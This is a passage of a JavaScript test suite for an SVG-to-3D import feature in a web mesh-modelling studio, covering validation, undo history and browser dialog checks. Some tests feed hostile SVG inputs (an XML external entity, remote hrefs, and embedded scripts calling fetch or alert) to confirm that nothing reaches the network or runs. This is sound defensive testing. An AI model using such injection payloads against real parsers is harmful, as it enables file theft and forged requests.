    assert.throws(() => S.svgTo3D(""), /Paste the SVG/); assert.throws(() => S.svgTo3D("   "), /Paste the SVG/); assert.throws(() => S.svgTo3D(null), /Paste the SVG/); assert.throws(() => S.svgTo3D("<html><body>hi</body></html>"), /does not look like an SVG/);
    assert.throws(() => S.svgTo3D(svg('<path d="M0 0L9 9" stroke="red" fill="none"/><text>x</text>')), /No filled shapes.*Ignored/); assert.throws(() => S.svgTo3D(svg('<rect width="0" height="50"/>')), /No filled shapes/);
    assert.throws(() => S.svgTo3D(svg('<path d="M10 0L10 100L10 50Z"/>')), /no width|no size|Nothing solid/); assert.throws(() => S.svgTo3D(svg('<rect width="1" height="5000"/>', "0 0 5000 5000"), { widthMm: 10 }), /tall; the limit is 2,000 mm/);
  });
  await t("no network, no files: while the hostile SVG is read, nothing calls fetch, XMLHttpRequest, WebSocket, http, https, net or dns", async () => {
    const calls = []; const spy = (n) => (...a) => { calls.push(n); throw new Error("network call attempted: " + n); }; const keep = {}, patch = (obj, name, label) => { keep[label] = [obj, name, obj[name]]; obj[name] = spy(label); };
    patch(globalThis, "fetch", "fetch"); globalThis.XMLHttpRequest = spy("XMLHttpRequest"); globalThis.WebSocket = spy("WebSocket"); const h = require("http"), hs = require("https"), net = require("net"), dns = require("dns"), fsx = require("fs");
    patch(h, "request", "http.request"); patch(h, "get", "http.get"); patch(hs, "request", "https.request"); patch(hs, "get", "https.get"); patch(net, "connect", "net.connect"); patch(net.Socket.prototype, "connect", "socket.connect"); patch(dns, "lookup", "dns.lookup"); patch(dns.promises, "lookup", "dns.promises.lookup");
    const readers = ["readFileSync", "readFile", "openSync", "createReadStream"]; for (const k of readers) patch(fsx, k, "fs." + k);
    try {
      S.svgTo3D(`<!DOCTYPE svg [<!ENTITY a SYSTEM "http://127.0.0.1:9/x">]><svg viewBox="0 0 10 10"><image href="http://127.0.0.1:9/i.png"/><use href="http://127.0.0.1:9/u.svg#a"/><rect width="5" height="5" fill="url(http://127.0.0.1:9/g)"/><script>fetch("http://127.0.0.1:9/")</script></svg>`);
      S.svgTo3D(svg('<path d="M0 0H50V50H0Z"/>'), { base: true });
    } finally { for (const [obj, name, orig] of Object.values(keep)) obj[name] = orig; delete globalThis.XMLHttpRequest; delete globalThis.WebSocket; }
    assert.deepStrictEqual(calls, [], "attempted: " + calls.join(", "));
  });

  // ------------------------------------------------------------------ the op
  const model = () => ({ parts: [C.newPart("plate", C.boxGeom(100, 4, 60).pos, C.boxGeom(100, 4, 60).idx)] });
  await t("op svg3d_add: registered, validates, adds ONE new part standing on the floor beside the model, keeps the model untouched, unique names", async () => {
    const r = build('<path fill-rule="evenodd" d="M0 0H100V100H0Z M30 30V70H70V30Z"/>'), op = S.encodeResult(r, "SVG shape"), m0 = model(); assert.deepStrictEqual(C.validateOps([op], m0), []); assert.ok(/INTERNAL/.test(C.OPS.svg3d_add.doc));
    const m1 = C.applyOp(m0, op); assert.strictEqual(m1.parts.length, 2); assert.strictEqual(m1.parts[1].name, "SVG shape"); assert.strictEqual(m0.parts.length, 1, "the input model is not changed"); const box = C.partBox(m1.parts[1]), cur = C.partBox(m1.parts[0]);
    near(box.min[1], cur.min[1], 1e-4, "bottom on the floor of the model"); assert.ok(box.min[0] >= cur.max[0] + 9.99, "beside the model, 10 mm gap"); near(box.size[0], 60, 1e-3); assert.strictEqual(C.applyOp(m1, op).parts[2].name, "SVG shape 2");
    assert.ok(volume(m1.parts[1].pos, m1.parts[1].idx) > 0 && edgeReport(m1.parts[1].pos, m1.parts[1].idx).bad === 0); const m2 = C.applyOp({ parts: [] }, op); assert.strictEqual(m2.parts.length, 1);
  });
  await t("op svg3d_add refuses broken data in plain words: bad base64, wrong counts, a triangle using a missing point, NaN, empty, lengths that are not whole points", async () => {
    const r = build('<rect width="50" height="50"/>'), good = S.encodeResult(r), m = model(), fail = (o, re) => assert.throws(() => C.applyOp(m, Object.assign({}, good, o)), re);
    fail({ pos: "!!!" }, /not valid base64/); fail({ nverts: good.nverts + 1 }, /counts do not match/); fail({ ntris: 99 }, /counts do not match/); fail({ pos: Buffer.from([1, 2, 3]).toString("base64") }, /bad point data/); fail({ idx: Buffer.from(new Uint32Array(4).buffer).toString("base64") }, /bad triangle data/);
    const bad = Uint32Array.from(r.idx); bad[2] = 9999; fail({ idx: Buffer.from(bad.buffer).toString("base64") }, /does not exist/); const nan = Float32Array.from(r.pos); nan[5] = NaN; fail({ pos: Buffer.from(nan.buffer).toString("base64") }, /not a number/);
    assert.ok(C.validateOps([Object.assign({}, good, { pos: "!!!" })], m).length > 0, "validation (before running) also refuses it"); assert.ok(C.validateOps([{ op: "svg3d_add" }], m).length > 0);
  });
  await t("op through the studio's history: apply, undo removes the part, redo brings back identical points, replaying the saved list gives the same bytes", async () => {
    const r = build('<circle cx="50" cy="50" r="40"/>'), h = C.makeHistory(model()); h.apply(C.stampNew([S.encodeResult(r)])); const added = h.model.parts[1];
    assert.strictEqual(h.model.parts.length, 2); h.undo(); assert.strictEqual(h.model.parts.length, 1); h.redo(); assert.strictEqual(h.model.parts.length, 2); assert.ok(Buffer.compare(Buffer.from(h.model.parts[1].pos.buffer), Buffer.from(added.pos.buffer)) === 0);
    let rep = model(); for (const o of h.ops) rep = C.applyOp(rep, o); assert.ok(Buffer.compare(Buffer.from(rep.parts[1].pos.buffer), Buffer.from(added.pos.buffer)) === 0, "replay"); assert.strictEqual(h.ops.length, 1, "ONE undoable op");
  });
  for (const l of logs) console.log("    " + l);

  // ------------------------------------------------------------------ Part 2: the real Pro screen in Chromium
  let chromium; try { ({ chromium } = require("playwright")); } catch { if (process.env.REQUIRE_BROWSER) throw new Error("REQUIRE_BROWSER is set but Playwright is not installed"); console.log("feature-svg3d browser tests: skipped (Playwright is not installed here)"); return done(); }
  const html = `<!doctype html><html><head><meta charset="utf-8"><script type="importmap">{"imports":{"three":"https://cdn.jsdelivr.net/npm/three@0.186.1/build/three.module.js","three/addons/":"https://cdn.jsdelivr.net/npm/three@0.186.1/examples/jsm/"}}</script><style>body{margin:0;background:#07050E;color:#eee;font:13px system-ui}.sheet{visibility:hidden}.sheet.open{visibility:visible}</style></head><body><aside id="sheet-mesh" class="sheet wide open"><div id="m3Root"></div></aside><script src="/app/mesh3d-core.js"></script><script src="/app/mesh3d.js"></script><script>window.SyokMesh3D.init({ api: async () => ({ text: "{}" }), openSheet() {}, showToast() {}, workerUrl: () => location.origin + "/worker" });window.SyokMesh3D.onOpen();</script></body></html>`;
  const server = http.createServer((req, res) => { const u = decodeURIComponent(req.url.split("?")[0]); if (u === "/") { res.setHeader("Content-Type", "text/html"); return res.end(html); } const f = path.join(root, u); if (f.startsWith(root) && fs.existsSync(f) && fs.statSync(f).isFile()) { res.setHeader("Content-Type", f.endsWith(".wasm") ? "application/wasm" : f.endsWith(".css") ? "text/css" : "text/javascript"); return res.end(fs.readFileSync(f)); } res.statusCode = 404; res.end(); });
  await new Promise((r) => server.listen(0, "127.0.0.1", r)); let br;
  try { br = await chromium.launch({ args: ["--use-gl=angle", "--use-angle=swiftshader", "--enable-unsafe-swiftshader", "--ignore-gpu-blocklist"] }); } catch (e) { server.close(); if (process.env.REQUIRE_BROWSER) throw e; console.log("feature-svg3d browser tests: skipped (no browser could be started: " + String(e.message).split("\n")[0] + ")"); return done(); }
  try {
    const page = await (await br.newContext({ viewport: { width: 1360, height: 900 } })).newPage(), errors = [], requests = []; page.on("pageerror", (e) => errors.push(e.message)); page.on("console", (m) => { if (m.type() === "error") errors.push("console: " + m.text()); }); page.on("request", (r) => requests.push(r.url()));
    await page.goto(`http://127.0.0.1:${server.address().port}/`); await page.waitForFunction("window.SyokMesh3D && document.querySelector('.m3p-mb[data-menu=\"Add\"]')", null, { timeout: 60000 });
    const W = (ms) => page.waitForTimeout(ms), parts = () => page.evaluate(() => window.SyokMesh3D._state().hist ? window.SyokMesh3D._state().hist.model.parts.map((p) => p.name) : null), dlg = () => page.evaluate(() => (document.getElementById("m3svDlg") || { textContent: "" }).textContent);
    const ok = (name, c) => { assert.ok(c, name); n++; console.log(" ✓ browser:", name); };
    await page.click('.m3p-mb[data-menu="File"]'); await W(80); await page.click('.m3p-it[data-act="new"]'); await W(500); assert.deepStrictEqual(await parts(), ["base plate"]);
    await page.click('.m3p-mb[data-menu="Add"]'); await W(100); const label = await page.evaluate(() => document.querySelector('.m3p-it[data-act="ext:svg-3d"]')?.textContent || "");
    ok("the Add menu holds “🔷 SVG to 3D (logo or shape)…”", /SVG to 3D \(logo or shape\)/.test(label)); const reqBefore = requests.length;
    await page.click('.m3p-it[data-act="ext:svg-3d"]'); await W(200); ok("clicking it opens the dialog (with Choose file, a paste box, the limits in plain words)", await page.evaluate(() => !!document.getElementById("m3svDlg") && !!document.getElementById("m3svText") && !!document.getElementById("m3svFile")) && /2 MB/.test(await dlg()) && /200,000/.test(await dlg()));
    const fonts = await page.evaluate(() => { const box = document.getElementById("m3svDlg"), all = [...box.querySelectorAll("*")], head = box.querySelector("[role=dialog] > div"); return { body: Math.max(...all.filter((e) => e !== head).map((e) => parseFloat(getComputedStyle(e).fontSize)).filter((x) => x)), head: parseFloat(getComputedStyle(head).fontSize) }; });
    ok("text sizes: body at most 13.5px, heading 15px (found " + fonts.body + " / " + fonts.head + ")", fonts.body <= 13.5 && fonts.head === 15);
    const sample = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><path fill-rule="evenodd" d="M50 0A50 50 0 1 1 49.9 0ZM50 25A25 25 0 1 0 50.1 25Z"/><text x="5" y="5">hello</text><rect x="0" y="0" width="5" height="5" fill="none" stroke="red"/><script>alert(1)</script></svg>';
    await page.fill("#m3svText", sample); await page.click("#m3svDlg button:text-is('Make 3D preview')"); await page.waitForFunction("/Triangles: /.test(document.getElementById('m3svMsg').textContent) || /Could not/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 20000 }); const txt = await dlg();
    ok("a pasted SVG gives the numbers: size, triangles, watertight yes, shapes, holes, ignored items", /Size: 60\.0 × 60\.0 × 3\.0 mm/.test(txt) && /Triangles: [\d,]+/.test(txt) && /Watertight \(closed solid\): yes/.test(txt) && /Separate shapes: 1, holes kept: 1/.test(txt) && /Ignored: .*text.*× 1/.test(txt) && /script \(never run\) × 1/.test(txt) && /stroke-only shapes/.test(txt));
    ok("a small picture of the outline is drawn, and nothing has been added to the model yet", (await page.evaluate(() => getComputedStyle(document.querySelector("#m3svDlg canvas")).display)) === "block" && JSON.stringify(await parts()) === '["base plate"]');
    await page.fill("#m3svW", "40"); await page.fill("#m3svD", "5"); await page.check("#m3svBase"); await page.click("#m3svDlg button:text-is('Update preview')"); await page.waitForFunction("/Size: 46\\.0 × 46\\.0 × 6\\.5 mm \\(including the base plate\\)/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 20000 });
    ok("changing width 40, depth 5 and adding a base plate updates the numbers (size grows by the plate)", /Watertight \(closed solid\): yes/.test(await dlg())); await page.fill("#m3svW", "60"); await page.fill("#m3svD", "3"); await page.uncheck("#m3svBase"); await page.click("#m3svDlg button:text-is('Update preview')"); await page.waitForFunction("/Size: 60\\.0 × 60\\.0 × 3\\.0 mm\\./.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 20000 });
    await page.click("#m3svDlg button:text-is('Use this result')"); await W(300); const after = await parts(); ok("“Use this result” adds the shape as a new part (" + JSON.stringify(after) + ")", after.length === 2 && after[1] === "SVG shape");
    const sz = await page.evaluate(() => { const p = window.SyokMesh3D._state().hist.model.parts[1], C = window.SyokMesh3DCore; return { size: C.partBox(p).size, tris: p.idx.length / 3, ops: window.SyokMesh3D._state().hist.ops.map((o) => o.op) }; });
    ok("it is the finished 60 × 60 × 3 mm solid, carried by ONE op named svg3d_add", Math.abs(sz.size[0] - 60) < 0.01 && Math.abs(sz.size[1] - 60) < 0.01 && Math.abs(sz.size[2] - 3) < 0.01 && sz.ops.filter((o) => o === "svg3d_add").length === 1);
    await page.evaluate(() => { document.activeElement && document.activeElement.blur && document.activeElement.blur(); }); await page.evaluate(() => document.getElementById("m3svDlg") && document.getElementById("m3svDlg").remove()); await page.keyboard.press("Control+z"); await W(300);
    ok("one Ctrl+Z removes it again", JSON.stringify(await parts()) === '["base plate"]'); await page.keyboard.press("Control+y"); await W(300); ok("Ctrl+Y brings it back", (await parts()).length === 2);
    // a hostile or too-big paste: refused with a plain message, the model untouched
    await page.keyboard.press("Control+z"); await W(200); await page.click('.m3p-mb[data-menu="Add"]'); await W(100); await page.click('.m3p-it[data-act="ext:svg-3d"]'); await W(200);
    await page.fill("#m3svText", '<svg viewBox="0 0 10 10"><path d="M0 0L1e308 1e308L0 1e308Z"/></svg>'); await page.click("#m3svDlg button:text-is('Make 3D preview')"); await page.waitForFunction("/Could not make a 3D shape/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 10000 });
    ok("absurd numbers are refused in plain words and the model is untouched", /too large to use/.test(await dlg()) && JSON.stringify(await parts()) === '["base plate"]');
    await page.fill("#m3svText", "x".repeat(2 * 1024 * 1024 + 10)); await page.click("#m3svDlg button:text-is('Make 3D preview')"); await page.waitForFunction("/bigger than 2 MB/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 15000 }); ok("a paste over 2 MB is refused", true);
    await page.setInputFiles("#m3svFile", { name: "logo.svg", mimeType: "image/svg+xml", buffer: Buffer.from(svg('<rect width="80" height="40"/>')) }); await page.waitForFunction("/Loaded logo\\.svg/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 10000 }); await page.click("#m3svDlg button:text-is('Make 3D preview')"); await page.waitForFunction("/Size: 60\\.0 × 30\\.0/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 10000 });
    ok("choosing an .svg file loads it into the box and builds it", true); await page.keyboard.press("Escape"); await W(100); ok("Esc closes the dialog", !(await page.evaluate(() => !!document.getElementById("m3svDlg"))));
    // review fixes: a refused apply must not say "Done"; the status line must give the size with the base plate
    await page.click('.m3p-mb[data-menu="Add"]'); await W(100); await page.click('.m3p-it[data-act="ext:svg-3d"]'); await W(200);
    await page.fill("#m3svText", svg('<rect width="80" height="40"/>')); await page.check("#m3svBase"); await page.click("#m3svDlg button:text-is('Make 3D preview')"); await page.waitForFunction("/including the base plate/.test(document.getElementById('m3svMsg').textContent)", null, { timeout: 20000 });
    await page.evaluate(() => { const h = window.SyokMesh3D._state().hist; window.__apply = h.apply; h.apply = () => { throw new Error("test: the studio refuses this change"); }; }); await page.click("#m3svDlg button:text-is('Use this result')"); await W(300);
    const refused = await dlg(); ok("when the studio refuses the change, the dialog says nothing was added (no “Done”), the button stays, and the model is untouched", /Nothing was added/.test(refused) && !/Done\./.test(refused) && JSON.stringify(await parts()) === '["base plate"]' && await page.evaluate(() => [...document.querySelectorAll("#m3svDlg button")].some((b) => b.textContent === "Use this result" && getComputedStyle(b).display !== "none")));
    await page.evaluate(() => { window.SyokMesh3D._state().hist.apply = window.__apply; }); await page.click("#m3svDlg button:text-is('Use this result')"); await W(300);
    ok("after the refusal is gone the same button adds the part, and the log line gives the size including the base plate", (await parts()).length === 2 && await page.evaluate(() => { const lg = window.SyokMesh3D.api().S.log; return /including the base plate/.test(lg[lg.length - 1].text) && /66\.0 × 36\.0/.test(lg[lg.length - 1].text); }));
    await page.keyboard.press("Escape"); await W(100);
    const outside = requests.slice(reqBefore).filter((u) => !u.startsWith("http://127.0.0.1:" + server.address().port + "/") && !/^data:|^blob:/.test(u)); ok("no network request was made by the dialog, the paste, the file or the build (" + (requests.length - reqBefore) + " requests, all local)", outside.length === 0);
    assert.deepStrictEqual(errors.filter((e) => !/Failed to load resource|ERR_/.test(e)), [], "page errors"); n++; console.log(" ✓ browser: no page errors, no console errors");
  } finally { await br.close(); server.close(); }
  done();
  function done() { if (failed.length) { console.error(`feature-svg3d: ${failed.length} failed:\n - ` + failed.join("\n - ")); process.exit(1); } console.log(`feature-svg3d: all ${n} checks passed`); }
})().catch((e) => { console.error(e); process.exit(1); });
